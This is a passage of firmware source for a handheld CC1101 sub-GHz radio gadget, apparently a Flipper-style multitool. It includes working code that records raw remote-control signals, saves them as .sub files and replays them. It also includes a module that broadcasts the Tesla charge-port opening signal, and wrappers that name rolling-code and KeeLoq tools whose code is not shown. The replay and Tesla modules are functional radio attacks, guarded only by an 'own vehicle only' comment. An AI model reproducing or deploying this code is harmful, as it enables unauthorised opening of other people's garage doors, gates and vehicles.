void setup() { fi = 9; ccRxInit(FXF[fi]); pinMode(SUBGHZ_RX_PIN, INPUT); haveCap = false; rN = 0; frame = false; }

// Save the held raw buffer as a Flipper RAW .sub to /subghz.
void saveRaw() {
  if (!haveCap) return;
  restoreSdAfterSharedSpi();
  if (!SD.exists("/subghz")) SD.mkdir("/subghz");
  char path[48]; snprintf(path, sizeof(path), "/subghz/raw_%lu.sub", (unsigned long)millis());
  File f = SD.open(path, FILE_WRITE);
  if (!f) { Fx::termLine("[-] SD write failed", C_RED); ccRxInit(FXF[fi]); return; }
  f.println("Filetype: Flipper SubGhz RAW File");
  f.println("Version: 1");
  f.print("Frequency: "); f.println((unsigned long)(FXF[fi] * 1000000.0));
  f.println("Preset: FuriHalSubGhzPresetOok650Async");
  f.println("Protocol: RAW");
  String line = "RAW_Data:";
  for (int i = 0; i < rN; i++) {
    line += ' '; line += rbuf[i];
    if (line.length() > 480) { f.println(line); line = "RAW_Data:"; }
  }
  if (line.length() > 9) f.println(line);
  f.close();
  ccRxInit(FXF[fi]); pinMode(SUBGHZ_RX_PIN, INPUT);
  Fx::termLine("[+] saved RAW .sub to /subghz", C_GRN);
}

void doCapture() {
  Fx::termLine("[*] listening - press remote...", C_TXT);
  ELECHOUSE_cc1101.setSidle(); ELECHOUSE_cc1101.setMHZ(FXF[fi]); ELECHOUSE_cc1101.SetRx();
  pinMode(SUBGHZ_RX_PIN, INPUT);
  rN = 0;
  int last = digitalRead(SUBGHZ_RX_PIN);
  uint32_t t0 = millis();
  while (digitalRead(SUBGHZ_RX_PIN) == last) {     // wait for activity (<=6s)
    if (millis() - t0 > 6000) { Fx::termLine("[-] no signal", C_RED); return; }
    if (featureExitButtonPressed()) { Fx::termLine("[-] cancelled", C_RED); return; }
    delay(1);
  }
  uint32_t tEdge = micros(), idle = micros();
  last = digitalRead(SUBGHZ_RX_PIN);
  while (rN < RC_MAX) {
    int cur = digitalRead(SUBGHZ_RX_PIN);
    uint32_t now = micros();
    if (cur != last) {
      int32_t dur = (int32_t)(now - tEdge);
      if (dur > 32000) dur = 32000;
      rbuf[rN++] = last ? dur : -dur;             // sign encodes the level we just left
      tEdge = now; last = cur; idle = now;
    } else if ((uint32_t)(now - idle) > 20000UL) {
      break;                                      // 20ms of silence ends the burst
    }
    if (featureExitButtonPressed()) break;
  }
  haveCap = (rN > 8);
  if (haveCap) { char l[28]; snprintf(l, sizeof(l), "[+] %d edges", rN); Fx::termLine(l, C_GRN); saveRaw(); }
  else         Fx::termLine("[-] too short", C_RED);
  frame = false;
}

void doReplay() {
  if (!haveCap) { Fx::termLine("[-] nothing captured", C_RED); return; }
  Fx::termLine("[>] replaying RAW x3...", C_ORA);
  ccTxInit(FXF[fi]);
  for (int rep = 0; rep < 3; rep++) {
    for (int i = 0; i < rN; i++) {
      int32_t d = rbuf[i];
      digitalWrite(SUBGHZ_TX_PIN, d > 0 ? HIGH : LOW);
      uint32_t us = d > 0 ? (uint32_t)d : (uint32_t)(-d);
      while (us > 16000) { delayMicroseconds(16000); us -= 16000; }
      delayMicroseconds(us);
    }
    digitalWrite(SUBGHZ_TX_PIN, LOW);
    delay(20);
    if (featureExitButtonPressed()) break;
  }
  ELECHOUSE_cc1101.setSidle();
  ccRxInit(FXF[fi]); pinMode(SUBGHZ_RX_PIN, INPUT);
  Fx::termLine("[+] sent", C_GRN);
}

void loop() {
  if (!frame) { redraw(); frame = true; }
  if (isButtonPressedEdge(BTN_RIGHT)) doCapture();
  if (isButtonPressedEdge(BTN_UP))    { fi = (fi + 1) % FXF_N; frame = false; }
  if (isButtonPressedEdge(BTN_DOWN))  doReplay();
}
}  // namespace RAWCAP

// ═══════════════════════ 10. Tesla Charge Port ═══════════════════════
// Sends the public Tesla charge-port signal. Pick a region in the list (the row you're
// on turns green), press Send to transmit. US cars use 315 MHz, EU/ROW use 433.92 MHz.
// For your own vehicle only.
namespace TESLA {
struct Tgt { double mhz; const char* name; };
static const Tgt TGT[] = { {315.00, "US   315.00 MHz"}, {433.92, "EU   433.92 MHz"} };
static const int NT = 2;
int  cur = 0; bool frame = false; uint32_t sent = 0;

// published Tesla charge-port message (OOK, ~400us/bit), transmitted several times
static const uint8_t MSG[] = {
  0,0,1,1,1,1,1,1,0,1,1,1,0,1,0,1,0,1,1,0,0,1,1,0,0,1,1,0,0,0,0,1,0,0,1,1,0,1,0,0,1,0,1 };
static const int MSGN = sizeof(MSG);

void txOne(double mhz) {
  ccTxInit(mhz);
  pinMode(SUBGHZ_TX_PIN, OUTPUT);
  for (int rep = 0; rep < 5; rep++) {
    for (int i = 0; i < MSGN; i++) { digitalWrite(SUBGHZ_TX_PIN, MSG[i] ? HIGH : LOW); delayMicroseconds(400); }
    digitalWrite(SUBGHZ_TX_PIN, LOW);
    delay(23);
  }
  ELECHOUSE_cc1101.setSidle();
  ccRxInit(mhz); pinMode(SUBGHZ_RX_PIN, INPUT);
}
void redraw() {
  Fx::header("Tesla Charge Port", false, C_RED);
  ccGuard();
  Fx::panel("Targets", 4, 56, 232, 46, C_GRY);
  for (int i = 0; i < NT; i++) {
    tft.setTextFont(1); tft.setTextSize(1);
    tft.fillRect(10, 68 + i * 14, 220, 12, C_BG);
    tft.setTextColor(i == cur ? C_GRN : C_GRY, C_BG);
    tft.setCursor(14, 68 + i * 14);
    tft.print(i == cur ? "> " : "  "); tft.print(TGT[i].name);
  }
  int top = 110;
  Fx::panel("Activity", 4, top, 232, Fx::bottom() - top - 4, C_GRY);
  Fx::termReset(top + 12);
  char l[32]; snprintf(l, sizeof(l), "sent: %lu", (unsigned long)sent);
  Fx::termLine(l, C_TXT);
  Fx::termLine("UP/DN target   R = open", C_GRY);
  Fx::nav("Back", "Down", "Exit", "Up", "Send");
}
void setup() { cur = 0; sent = 0; frame = false; ccRxInit(TGT[0].mhz); }
void loop() {
  if (!frame) { redraw(); frame = true; }
  if (isButtonPressedEdge(BTN_UP))    { cur = (cur - 1 + NT) % NT; frame = false; }
  if (isButtonPressedEdge(BTN_DOWN))  { cur = (cur + 1) % NT; frame = false; }
  if (isButtonPressedEdge(BTN_RIGHT)) {
    Fx::termLine("[>] opening port...", C_ORA);
    txOne(TGT[cur].mhz); sent++;
    frame = false;   // refresh the sent counter
  }
}
}  // namespace TESLA

}  // anonymous namespace

// ═══════════════════════ public feature wrappers ═══════════════════════
// Each wrapper adapts an inner tool to runFxFeature(): setup/loop/exit, with the
// loop handling its own BTN_LEFT / Exit. CC1101 tools release the bus on exit.

#define FX_WRAP_CC(PUB, INNER)                                              \
  namespace PUB {                                                           \
    void setup() { feature_exit_requested = false;                         \
                   setTouchButtonInputEnabled(true); INNER::setup(); }      \
    void loop()  { maintainTouchNavBar(); INNER::loop();                   \
                   if (fxLeave()) feature_exit_requested = true; delay(6); }\
    void exit()  { ELECHOUSE_cc1101.setSidle();                            \
                   fxsw.disableReceive(); fxsw.disableTransmit();           \
                   restoreSdAfterSharedSpi(); }                             \
  }

FX_WRAP_CC(FxFreq,    FA)
FX_WRAP_CC(FxOok,     OOK)
FX_WRAP_CC(FxRoll,    ROLL)
FX_WRAP_CC(FxSubWF,   WF)
FX_WRAP_CC(FxBitflip, BF)
FX_WRAP_CC(FxKeeloq,  KL)
FX_WRAP_CC(FxRc,      RC)
FX_WRAP_CC(FxRawCap,  RAWCAP)
FX_WRAP_CC(FxTesla,   TESLA)

// Flipper .sub: its loop does its own exit handling for the list vs play states,
// so the wrapper only adds the top-level Exit/Back-from-list bail-out.
namespace FxFlipper {
  void setup() { feature_exit_requested = false; setTouchButtonInputEnabled(true); FLIP::setup(); }
  void loop()  {
    maintainTouchNavBar();
    FLIP::loop();
    // in the file list (not playing), LEFT/Exit leaves the feature
    if (!FLIP::playing && (isButtonPressedEdge(BTN_LEFT) || featureExitButtonPressed()))
      feature_exit_requested = true;
  }
  void exit()  { ELECHOUSE_cc1101.setSidle(); restoreSdAfterSharedSpi(); }
}
